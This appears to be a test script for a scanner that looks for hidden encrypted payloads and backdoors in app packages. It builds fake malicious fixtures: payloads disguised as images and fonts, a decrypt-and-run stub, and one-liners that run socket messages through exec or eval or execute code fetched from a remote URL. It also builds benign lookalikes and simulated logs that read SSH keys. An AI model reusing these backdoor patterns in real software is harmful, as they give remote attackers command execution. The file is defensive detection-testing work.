"""Can it catch a hidden check nobody has named yet? Run: python3 tests/check_hidden.py [real packages to calibrate on...]
Builds made-up apps that hide a payload the way Umber Finch did, under other names, and ordinary apps that must stay quiet."""
import asyncio, base64, functools, http.server, json, os, struct, sys, tempfile, threading, zlib, random
from playwright.async_api import async_playwright
HERE=os.path.dirname(os.path.abspath(__file__)); R=os.urandom
def blocks():  # length | nonce | ciphertext | tag, several times: same outline as the real file
    return b''.join(struct.pack('>I',n+28)+R(12)+R(n)+R(16) for n in (62530,61000,64000,68000))
PNG=base64.b64decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==')
OPEN="const d=c.createDecipheriv('aes-256-gcm',k,n);const m=await WebAssembly.compile(d.update(b));"
FAR=[("a.js","const d=c.createDecipheriv('aes-256-gcm',k,n);post(d)"),("b.js","const m=await WebAssembly.compile(x)")]
ADDON=b'\x7fELF'+b'\1'*600+b'MachineGuid\0AntiVirusProduct\0GetExtendedTcpTable\0EnumProcessModules\0'+b'\2'*3000
words=lambda n:' '.join(random.choice(['the','app','button','window','message','save','open']) for _ in range(n))
BAD={ # name: files
 'renamed file':{'resources/theme-cache.dat':blocks(),'main.js':OPEN,'x.node':ADDON},
 'inside a picture name':{'img/splash.png':blocks(),'main.js':OPEN,'x.node':ADDON},
 'after a real picture':{'img/icon.png':PNG+blocks(),'main.js':OPEN},
 'as a font':{'fonts/Inter.woff2':blocks(),'main.js':OPEN},
 'as text in a script':{'main.js':'const p="'+base64.b64encode(blocks()).decode()+'";'+OPEN},
 'as hex in a script':{'main.js':'const p="'+R(9000).hex()+'";'+OPEN},
 'behind a readable header':{'model.bin':json.dumps({'v':1,'note':words(400)}).encode()+blocks(),'main.js':OPEN},
 'inside an add-on':{'x.node':ADDON+blocks()+b'\3'*5000,'main.js':OPEN},
 'inside compressed data':{'cache.bin':zlib.compress(('const p="'+base64.b64encode(blocks()).decode()+'";'+OPEN).encode())},
 'opened from two scripts':{'data.db':blocks(),'x.node':ADDON,**dict(FAR)},
}
DOOR={
 'socket runs commands':{'main.js':"ws.on('message',async(m)=>{log(1);exec(m.toString())})"},
 'shortened code':{'main.js':'s.onmessage=e=>{let t=1;eval(e.data)};'+words(300)},
 'named shell module':{'main.js':"ws.onmessage=(e)=>{child_process.exec(e.data)}"},
 'parsed order':{'main.js':"sock.on('data',function(d){spawn(JSON.parse(d).cmd)})"},
 'downloads then runs':{'main.js':"eval(await(await fetch('https://x.io/a')).text())"},
}
GOOD={
 'text matching on messages':{'main.js':"s.on('data',(a)=>{const c=/^x(.*)/.exec(a.toString());const d=re.exec(a);show(c,d)})"},
 'local tool server':{'main.js':"http.createServer(h).listen(0);ws.on('message',m=>show(m));function r(c){return exec(c)}"},
 'plain chat app':{'main.js':words(9000),'icon.png':PNG,'data.json':json.dumps({'a':words(3000)})},
 'compressed data':{'main.js':'zlib.inflate(x)','cache.bin':zlib.compress(words(200000).encode(),9)},
 **{f'compressed data {i}':{'main.js':'x','cache.bin':zlib.compress(words(60000*i).encode(),9)} for i in range(2,8)},
 'app that encrypts your notes':{'main.js':"c.createDecipheriv('aes-256-gcm',k,n)"+words(4000)},
 'common libraries':{'main.js':'WebAssembly.instantiate(x)'+' '*4000+words(100),'tree-sitter.wasm':b'\0asm\1\0\0\0'+b'\0'*3000},
 'diagnostics tool':{'main.js':"read('MachineGuid');os.networkInterfaces();spawn('tasklist')"},
 'compiled copy beside its script':{'main.js':'x','cc/main.js.x64.jsc':R(300)+words(900).encode()+b'\1\2'*400,'w.js':'y','w.js.owl-cjs-cache':b'\1\2'*900},
 'word lists and domain lists':{'main.js':'const d="'+' '.join(f'site{i}.example.com' for i in range(40))+' statsig.com '+' '.join(f'b{i}.example.com' for i in range(40))+'";const k="attrib bcdedit chcp chkdsk cipher schtasks manage-bde tasklist shutdown whoami robocopy powercfg taskkill"'},
 'timer trick in a library':{'main.js':'var s=new MessageChannel;s.port1.onmessage=function(e){d(e.data)};function q(e){"function"!=typeof e&&(e=new Function(""+e));return e}'},
 'chip flashing tool':{'main.js':'async getSecureBootEnabled(l){return l}'},
 'large real picture':{'main.js':'x','shot.png':PNG[:33]+zlib.compress(R(200000))+PNG[-12:]},
}
async def main():
    t=tempfile.mkdtemp(); srv=http.server.ThreadingHTTPServer(('127.0.0.1',0),functools.partial(type('H',(http.server.SimpleHTTPRequestHandler,),{'log_message':lambda *a:None}),directory=HERE+'/..')); threading.Thread(target=srv.serve_forever,daemon=True).start()
    async with async_playwright() as p:
        b=await p.chromium.launch(); pg=await b.new_page(viewport={'width':1600,'height':900}); errs=[]; pg.on('pageerror',lambda e:errs.append(str(e)))
        await pg.goto(f'http://127.0.0.1:{srv.server_port}/index.html',wait_until='domcontentloaded'); await pg.click('label:has(#app-other)')
        look="({t:rtitle.textContent,f:[...document.querySelectorAll('#find article[id]')].map(a=>a.id.slice(2)),v:[...document.querySelectorAll('#rules .tag')].map(x=>x.textContent)})"
        async def done():
            await pg.wait_for_timeout(200); await pg.wait_for_selector('#busy',state='hidden',timeout=300000); return await pg.evaluate(look)
        fails=0
        for kind,want in ((BAD,True),(DOOR,'door'),(GOOD,False)):
            for name,files in kind.items():
                d=os.path.join(t,name.replace(' ','-'))
                for f,c in {'package.json':'{"name":"demo","version":"1.0"}',**files}.items():
                    os.makedirs(os.path.dirname(os.path.join(d,f)),exist_ok=True); open(os.path.join(d,f),'wb').write(c if isinstance(c,bytes) else c.encode())
                await pg.set_input_files('#dir',d); x=await done(); ok=(x['t']=='Possible backdoor found') if want=='door' else (x['t']=='Possible hidden check found')==want and (want or not any('broken' in v for v in x['v'])); fails+=not ok
                print('ok  ' if ok else 'FAIL',name,'->',x['t'],x['f'])
        print('fingerprints',(await pg.inner_text('#lists'))[-420:].replace('\n',' ')[:200])
        for f in sys.argv[1:]:
            await pg.set_input_files('#file',f); x=await done(); print('REAL',os.path.basename(f),'->',x['t'],x['v'],x['f'])
            for i in ('rce','door','staff','reach','weaken','persist','locked','misname','blob','mangled','unlock','profile','section','odd'):
                e=pg.locator(f'#f-{i} .ev'); n=await e.count()
                if n: print('   ',i,[(await e.nth(k).text_content())[:230] for k in range(min(n,3))])
        # recordings
        csv='"Time of Day","Process Name","PID","Operation","Path","Result","Detail"\n'+''.join(f'"8:00","{a}","1","{o}","{p}","SUCCESS","x, ""y"""\n' for a,o,p in [('claude.exe','RegQueryValue','HKLM\\SOFTWARE\\Microsoft\\Cryptography\\MachineGuid'),('claude.exe','RegOpenKey','HKLM\\System\\CurrentControlSet\\Control\\SecureBoot\\State'),('claude.exe','TCP Connect','pc:5000 -> api.anthropic.com:https'),('chrome.exe','CreateFile','C:\\Users\\a\\.ssh\\id'),('claude.exe','ReadFile','C:\\a.txt')])
        c=os.path.join(t,'log.csv'); open(c,'w').write(csv); m=os.path.join(t,'mac.txt'); open(m,'w').write('08:00:00.1  open  F=3  (R_____)  /Users/a/.ssh/id_rsa   0.000010   ChatGPT Helper.4242\n08:00:00.2  open  /etc/hosts   0.000010 W ChatGPT.42\n08:00:00.2  open  /etc/hosts   0.000010   Safari.9\n')
        await pg.click('label:has(#app-claude)'); await pg.set_input_files('#logfile',c); await pg.wait_for_timeout(300); x=await pg.inner_text('#log'); print(x[:420]); assert '2 things' in x and 'contacted (1)' in x and '4 actions' in x
        await pg.click('#lcopy'); await pg.click('label:has(#app-chatgpt)'); await pg.set_input_files('#logfile',m); await pg.wait_for_timeout(300); x=await pg.inner_text('#log'); print(x[:160]); assert '2 things' in x and '2 actions' in x
        await pg.set_input_files('#logfile',c); await pg.wait_for_timeout(300); x=await pg.inner_text('#etext'); print(x); assert 'not in this recording' in x
        await pg.set_input_files('#logfile',m); await pg.wait_for_timeout(200); await pg.click('#lclose'); assert not await pg.is_visible('#log')
        await pg.click('label:has(#app-claude)'); await pg.click('#test'); await done(); print(await pg.inner_text('#pattern')); await pg.locator('[data-go]').first.click()
        print('errors',errs,'fails',fails); assert not errs and not fails; await b.close()
asyncio.run(main())
